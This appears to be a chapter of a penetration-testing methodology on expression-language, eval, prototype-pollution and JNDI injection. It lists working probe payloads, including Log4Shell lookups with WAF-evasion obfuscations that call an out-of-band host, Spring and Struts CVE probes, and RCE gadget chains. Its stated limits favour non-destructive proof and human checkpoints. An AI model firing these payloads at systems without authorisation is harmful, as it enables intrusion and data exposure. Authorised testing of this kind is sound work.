# 06 — Expression language, code eval, prototype pollution, lookups

## Expression languages (Java)
- **SpEL** (Spring): `${7*7}` / `#{7*7}`; proof `#{T(java.lang.Math).max(1847,593)}`; class access `T(java.lang.Runtime)` = exec reach.
  Hotspots: Spring Cloud Function `spring.cloud.function.routing-expression` header (CVE-2022-22963),
  Spring Cloud Gateway actuator routes (CVE-2022-22947), error-page/whitelabel echoes, `@Value` from user data.
- **OGNL** (Struts, Confluence): `%{1847*593}` in params/URL/`Content-Type`; Confluence `${@java.lang.Math@max(...)}` in URI (CVE-2022-26134 class).
- **JSF/EL**: `#{1847*593}`, `${facesContext}`. **MVEL/JEXL/Groovy**: rules engines, "custom formula", workflow builders.

## Eval-like sinks (any stack)
- "Formula", "custom field", "calculated column", "rules", "filter expression", "sandbox" features → test math first:
  `1847*593`, then language tells: `"a".repeat(3)` (JS), `"a"*3` (Python), `'a'.upcase` (Ruby), `strrev('ab')` (PHP).
- Node `vm` is NOT a sandbox: `this.constructor.constructor("return process")()` → reach = proof (no command needed).
- Python `eval` on input: `__import__('math').factorial(7)` → 5040 proof.

## Server-side prototype pollution (Node)
- JSON bodies merged into objects (`lodash.merge`, `Object.assign` deep variants). Detect safely, no exec:
  - `{"__proto__":{"json spaces":10}}` → Express JSON responses become indented (classic; it persists for every user until restart — prefer the status-code variant first).
  - `{"__proto__":{"status":510}}` / `{"constructor":{"prototype":{...}}}` → error status changes.
  - Prefer the non-persistent / self-limiting probes; pollution persists PER PROCESS for all users → affects others.
    CHECKPOINT before ANY prototype-pollution probe on production. Note it in the hand-off.
- Gadgets to RCE (child_process `shell`/`NODE_OPTIONS`/`execArgv`) → never fire on production; report reach + gadget evidence.

## JNDI / lookup injection (Log4Shell class)
- `${jndi:dns://<oob-token>.<oob>/a}` in headers (User-Agent, X-Forwarded-For, Referer, X-Api-Version), params,
  login usernames. DNS callback = vulnerable lookup. Use `dns://` (or `ldap://` only to YOUR oob, no payload class).
- Variants for WAFs: `${${lower:j}ndi:...}`, `${${::-j}${::-n}di:...}`.
- Also: Apache Commons Text `${script:...}`(Text4Shell) → only `${dns:...}`-style proof; Spring `${...}` placeholders.

## GraphQL / ORMs
Not RCE by themselves; look for custom scalars or resolvers that eval/convert — same math-first approach.

## Spring / Java expression hotspots (detail)
- **Spring4Shell CVE-2022-22965**: JDK 9+, Spring MVC data binding on Tomcat WAR → `class.module.classLoader…` params
  rewrite Tomcat's access-log config (= file write). Safe detection: `?class.module.classLoader.DefaultAssertionStatus=x`
  → 400 on vulnerable vs 200 on patched (widely used non-destructive check). Never send the AccessLogValve chain.
- **Spring Cloud Function CVE-2022-22963**: header `spring.cloud.function.routing-expression: T(java.lang.Math).max(1847,593)`
  on `/functionRouter` → evaluation shows in error/response. **Spring Cloud Gateway CVE-2022-22947**: actuator
  `/actuator/gateway/routes` writable → SpEL in filter args (needs actuator exposure → report the exposure + version).
- **Spring Boot actuator → RCE paths** (report exposure, don't execute): `/actuator/env` POST + `/actuator/refresh`
  (writable env → `spring.cloud.bootstrap.location`, `eureka.client.serviceUrl` XStream, `logging.config` → Logback
  `JoranConfigurator` loads a remote logback.xml with JNDI/`<insertFromJNDI>` → RCE; "Leveraging Spring Boot logging
  config" is a Top-10-2024 nominee), `/actuator/jolokia` (`reloadByURL` of logback, `createJNDIRealm`), `/actuator/heapdump`
  (secrets → report as info disclosure, mask values). Proof rung: env property set to an OOB URL that is FETCHED (HTTP
  callback) = server loads attacker config → checkpoint before serving any real config.
- **Struts2 OGNL**: `Content-Type: %{…}` (S2-045), `redirect:${…}`, `?debug=command`, file upload param name
  manipulation CVE-2023-50164 / CVE-2024-53677 (path traversal → JSP write; detection = version only). Proof OGNL math:
  `%{1847*593}` in the vulnerable sink.
- **Confluence**: CVE-2022-26134 (OGNL in URI `/${…}/`), CVE-2023-22527 (template injection in `text-inline.vm`,
  8.0–8.5.3). Detection: `ajs-version-number` meta tag (or `/rest/applinks/1.0/manifest`) + advisory range.
- **JSF/EL**: `#{…}` in `javax.faces` params on old Mojarra/MyFaces; Apache Unomi MVEL/OGNL (CVE-2020-13942).
- **Groovy**: Jenkins script console / pipeline checks (`checkScriptCompile` sandbox escapes, CVE-2019-1003000 family).

## PHP code injection sinks
`eval`, `assert` (PHP < 8 string assert), `preg_replace` `/e` (PHP < 7), `create_function`, `call_user_func($user)`,
`$func($arg)` variable functions, `include $user` (LFI → chapter 11), `extract($_GET)` overwriting variables used
later in includes/callbacks. Tells: PHP errors mentioning `eval()'d code`, `assert()`.

## Python code injection sinks
`eval`/`exec` on "formula", "filter", "calculator", "rule" inputs; `pandas.eval`/`DataFrame.query` on user strings
(engine=python); `numexpr`; `jinja2.Template(user)`; `yaml.load`; `pickle`; `subprocess(..., shell=True)` (→ ch.02);
`str.format(user, obj)` → attribute walk info disclosure (`{obj.__class__.__init__.__globals__[SECRET]}`) — no exec,
but leaks config.

## Node code injection & server-side prototype pollution (detail)
- Sinks: `eval`, `new Function`, `vm.runInNewContext` (not a sandbox), `setTimeout(string)`, `require(user)`,
  `child_process.exec(user)`, template `compile(user)`, `mathjs.evaluate` old versions, `expr-eval` (CVE-2025-13204),
  JSONPath Plus `JSONPath({json, path: user})` eval (CVE-2025-1302, < 10.3.0) — "filter expressions" in APIs.
- **SSPP detection without side effects for others is hard** — options that only affect YOUR response:
  1. `{"__proto__":{"status":555}}` then trigger a JSON parse error on a SEPARATE request → status 555 means global
     pollution (it persists! affects everyone) — **checkpoint**.
  2. Safer: look for reflection of merged objects in your own response (`{"__proto__":{"hbx":1}}` → response object
     now has `hbx` though you didn't set it) — still global.
  Treat ALL SSPP probes on production as checkpoint items; propose a time window to the human/program.
- SSPP → RCE gadgets: `child_process.spawn/fork` options (`shell`, `NODE_OPTIONS=--require /proc/self/environ`,
  `argv0`, `execArgv`), EJS `outputFunctionName`/`escapeFunction`, Pug `block`, Handlebars `pendingContent`. Never fire.

## JNDI / lookups (detail)
- Log4Shell CVE-2021-44228 (log4j-core 2.0-beta9–2.14.1; 2.15 partial; fixed 2.17.1 for all variants). Payload:
  `${jndi:dns://<token>.<oob>/x}` → DNS-only proof (no LDAP class served). Spray points: User-Agent, Referer,
  X-Forwarded-For, X-Api-Version, `username` on login, search fields, any header logged by Java services (also
  INTERNAL services that log your input later — callbacks may come minutes later from a different IP).
  Obfuscations: `${${lower:j}${lower:n}di:dns://…}`, `${${::-j}ndi:…}`, `${jndi:${lower:d}ns://…}`.
- Text4Shell CVE-2022-42889 (commons-text 1.5–1.9 `StringSubstitutor` with `${script:…}`/`${dns:…}`/`${url:…}`):
  proof `${dns:address|<token>.<oob>}` → DNS resolution.
- Spring `@Value`/property placeholders and Apache Commons Configuration interpolation (CVE-2022-33980) — same family.
